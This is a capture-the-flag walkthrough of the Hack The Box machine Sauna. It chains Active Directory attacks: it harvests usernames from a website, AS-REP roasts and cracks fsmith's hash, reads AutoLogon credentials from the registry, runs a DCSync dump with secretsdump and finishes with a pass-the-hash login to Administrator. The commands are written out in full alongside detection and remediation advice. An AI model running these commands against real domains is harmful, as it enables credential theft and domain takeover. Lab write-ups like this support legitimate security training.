---
title: "Sauna — Hack The Box AD Walkthrough"
description: "Complete Active Directory walkthrough of HTB Sauna: OSINT username harvesting from the bank website, AS-REP Roasting fsmith, WinRM foothold, AutoLogon registry credentials for svc_loanmgr, DCSync via secretsdump, and Administrator Pass-the-Hash."
pubDate: 2026-07-23
platform: "Hack The Box"
os: "Windows"
difficulty: "Easy"
category: "Active Directory"
order: 4
tags: ["htb", "active-directory", "as-rep-roasting", "autologon", "winrm", "dcsync"]
---

## 1. Introduction

**Sauna** is an ideal Active Directory lab for practicing **end-to-end attack chaining**: turning public employee names from a corporate website into a valid Kerberos username, capturing an AS-REP hash, harvesting plaintext **AutoLogon** credentials from the Windows Registry, and pivoting into Domain Admin via **DCSync**.

Every transition exploits a standard Windows/AD feature configured carelessly rather than a software vulnerability.

---

## 2. Complete Attack Chain

```text
Web Site (Port 80 — Egotistical Bank)
   Employee names -> username list (fsmith)
          |
          v
  AS-REP Roasting (GetNPUsers.py)
   fsmith:Thestrokes23
          |
          v
  WinRM Shell (evil-winrm :5985)
   WinPEAS / Reg Query (Winlogon AutoLogon)
          |
          v
  svc_loanmgr : Moneymakestheworldgoround!
   DS-Replication-Get-Changes(-All)
          |
          v
  DCSync (impacket-secretsdump / MS-DRSR)
   Administrator NTLM Hash -> Pass-the-Hash
```

---

## 3. Reconnaissance

Start with a full TCP port scan:

```bash
sudo nmap -sC -sV -p- --min-rate 1500 <TARGET_IP> -oA nmap/sauna
```

Key open ports confirm a Windows Server Domain Controller hosting an IIS site:

```text
53/tcp    DNS
80/tcp    HTTP (IIS — Egotistical Bank)
88/tcp    Kerberos
135/tcp   MSRPC
139/445   SMB
389/636   LDAP / LDAPS (EGOTISTICAL-BANK.LOCAL)
3268/3269 Global Catalog
5985/tcp  WinRM
```

Update `/etc/hosts`:

```bash
echo "<TARGET_IP> egotistical-bank.local sauna.egotistical-bank.local" | sudo tee -a /etc/hosts
```

### Checking Naming Context & Gathering Usernames

Confirm the LDAP base DN with `ldapsearch`:

```bash
ldapsearch -x -H ldap://<TARGET_IP> -s base namingcontexts
```

- `-x`: use simple bind (anonymous when no `-D` is passed).
- `-s base`: query only the rootDSE object itself.

Next, browse the **Egotistical Bank** website on port `80`. The **About** page lists real employee names (including *Fergus Smith*, *Shaun Matthews*, *Hugo Smith*, etc.). Generate common enterprise username permutations (`flast`, `first.last`, `firstlast`) using `username-anarchy`:

```bash
username-anarchy -i names.txt > usernames.txt
```

*(Note: Testing usernames via Kerberos **`kerbrute userenum`** does **not** increment bad-password lockout counters because no password is submitted—the KDC simply returns `KDC_ERR_C_PRINCIPAL_UNKNOWN` for invalid names vs `KDC_ERR_PREAUTH_REQUIRED` for valid accounts.)*

```bash
kerbrute userenum --dc <TARGET_IP> -d EGOTISTICAL-BANK.LOCAL usernames.txt
```

---

## 4. Initial Access: AS-REP Roasting `fsmith`

Test the candidate username list directly against the KDC using **`GetNPUsers.py`**:

```bash
impacket-GetNPUsers EGOTISTICAL-BANK.LOCAL/ -usersfile usernames.txt \
  -dc-ip <TARGET_IP> -format hashcat -outputfile fsmith.asrep
```

Because **`fsmith`** has **`Do not require Kerberos preauthentication`** (`DONT_REQ_PREAUTH` / `UF_DONT_REQUIRE_PREAUTH`) enabled, the KDC skips verifying an encrypted timestamp and returns an `AS-REP` blob encrypted with `fsmith`'s long-term secret key:

```text
[+] fsmith has no pre auth required. Dumping hash to crack offline:
$krb5asrep$18$fsmith@EGOTISTICAL-BANK.LOCAL:...
```

### Matching Encryption Type to Hashcat Mode

Always inspect the numeric encryption-type field right after `$krb5asrep$`:
- **`$23$`** (RC4-HMAC) → use Hashcat mode **`-m 18200`**.
- **`$18$`** (AES-256-CTS-HMAC-SHA1-96) → use Hashcat mode **`-m 32200`** *(requires Hashcat post-v6.2.6; AES-128 `etype 17` uses **`-m 32100`**)*. *(Note: older versions of Impacket or legacy labs forced `etype 23` RC4 downgrade when requesting AS-REP, whereas newer KDCs/Impacket may return `etype 18`.)*

```bash
# For etype 23 (RC4):
hashcat -m 18200 fsmith.asrep /usr/share/wordlists/rockyou.txt -O
# For etype 18 (AES-256):
hashcat -m 32200 fsmith.asrep /usr/share/wordlists/rockyou.txt -O
```

Recovered credentials:

```text
EGOTISTICAL-BANK.LOCAL\fsmith : Thestrokes23
```

Connect interactively over WinRM (`5985/tcp`) and read `user.txt`:

```bash
evil-winrm -i <TARGET_IP> -u fsmith -p 'Thestrokes23'
```

---

## 5. Local Enumeration → `svc_loanmgr` Credentials

Once inside the target as `fsmith`, run `WinPEASx64.exe` (or check registry credentials directly). Under **`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`**, Windows **AutoLogon** stores plaintext credentials whenever configured manually without LSA Secrets protection:

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

This exposes a service account password directly in the registry:

```text
DefaultUserName  REG_SZ  svc_loanmgr
DefaultPassword  REG_SZ  Moneymakestheworldgoround!
```

### Why This Happens

`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon` is **world-readable by standard local/authenticated users**. When administrators configure `AutoAdminLogon = 1` and drop `DefaultPassword` into that key directly, any low-privileged user who gains a shell on the host can read the plaintext credential. Even when AutoLogon is genuinely required (such as on dedicated kiosks), administrators must store the secret inside **LSA Secrets** via **Sysinternals Autologon** (which only `SYSTEM` can read).

---

## 6. Domain Admin via DCSync (`svc_loanmgr`)

Run **SharpHound** / **bloodhound-python** with `svc_loanmgr` (or `fsmith`) to map the full AD attack graph:

```bash
bloodhound-python -d EGOTISTICAL-BANK.LOCAL -u svc_loanmgr -p 'Moneymakestheworldgoround!' \
  -ns <TARGET_IP> -c All --zip
```

BloodHound reveals that **`svc_loanmgr`** holds both extended replication rights on the domain root:

- `DS-Replication-Get-Changes` (`1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`)
- `DS-Replication-Get-Changes-All` (`1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`)

Together, these permissions let `svc_loanmgr` impersonate a Domain Controller over **`MS-DRSR` (`IDL_DRSGetNCChanges`)** and replicate every password hash in `NTDS.dit` directly from the DC:

```bash
impacket-secretsdump 'EGOTISTICAL-BANK.LOCAL/svc_loanmgr:Moneymakestheworldgoround!'@<TARGET_IP> -just-dc-ntlm
```

Extract the built-in **Administrator** NTLM hash and log in with Pass-the-Hash via WinRM:

```bash
evil-winrm -i <TARGET_IP> -u Administrator -H '<ADMIN_NT_HASH>'
```

Grab `C:\Users\Administrator\Desktop\root.txt`.

---

## 7. Detection & Defensive Remediation

| Stage | Relevant Telemetry / Event IDs | Mitigation |
|---|---|---|
| Username enumeration | Burst of Windows Security **`4768`** / **`4771`** with `0x6` (`KDC_ERR_C_PRINCIPAL_UNKNOWN`) | Do not rely on username secrecy; enforce MFA, strong passwords, and Kerberos monitoring |
| AS-REP Roasting | **`4768`** with `PreAuthType: 0` | Remove `DONT_REQ_PREAUTH` from all domain accounts |
| Plaintext AutoLogon | Registry audit events on `HKLM\...\Winlogon\DefaultPassword` | Remove `DefaultPassword` immediately; if AutoLogon is required, use **Sysinternals Autologon** (LSA Secrets) |
| DCSync | **`4662`** with replication GUIDs `1131f6aa` / `1131f6ad` from non-DC principals | Audit domain root ACLs continuously; restrict replication rights strictly to Domain Controllers |

---

## 8. References

- **RFC 4120** — *The Kerberos Network Authentication Service (V5)*
- **Microsoft Learn** — *Turn on automatic logon in Windows* & **Sysinternals Autologon**
- **MS-DRSR** — *Directory Replication Service (DRS) Remote Protocol*
- MITRE ATT&CK **T1558.004** — *AS-REP Roasting*
- MITRE ATT&CK **T1552.002** — *Unsecured Credentials: Credentials in Registry*
- MITRE ATT&CK **T1003.006** — *OS Credential Dumping: DCSync*
